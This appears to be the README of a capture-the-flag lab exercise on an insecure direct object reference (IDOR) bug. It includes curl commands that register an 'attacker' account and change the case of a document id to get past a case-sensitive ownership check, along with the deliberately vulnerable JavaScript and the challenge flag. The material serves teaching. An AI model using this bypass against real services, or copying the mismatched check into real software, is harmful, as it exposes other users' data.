# Basic IDOR — Hard

**Category:** 05-idor
**Flag:** `FLAG{basic_idor_hard_ok}`

## Objective

Document ids are now opaque strings like `DOC-1001`, and ownership is
enforced through a `Map` keyed by the id. The check itself is correct
— the bug is a mismatch between it and the lookup underneath it.

## Run

```bash
./run.sh   # port 13003
```

## Curl

```bash
curl -s -X POST http://localhost:13003/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}'
TOKEN=$(curl -s -X POST http://localhost:13003/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

# exact case → correctly denied
curl -s http://localhost:13003/api/documents/DOC-1001 -H "Authorization: Bearer $TOKEN"

# different case → bypass
curl -s http://localhost:13003/api/documents/doc-1001 -H "Authorization: Bearer $TOKEN"
```

## The Bug

```js
if (ownershipMap.has(id) && ownershipMap.get(id) !== req.userId) {
  return res.status(403)...;          // only runs when `has(id)` finds an EXACT-CASE key
}
const doc = documents.find((d) => d.id.toLowerCase() === id.toLowerCase()); // 🚨 case-insensitive
```

`ownershipMap` was populated with the exact-case id (`DOC-1001`).
Request a different case and `Map.has()` returns `false` — the
ownership check is skipped entirely, treated as "nothing to enforce" —
while the document lookup underneath still resolves it case-
insensitively and returns the record. Two code paths disagreeing about
what "the same id" means is a surprisingly common real-world IDOR root
cause.
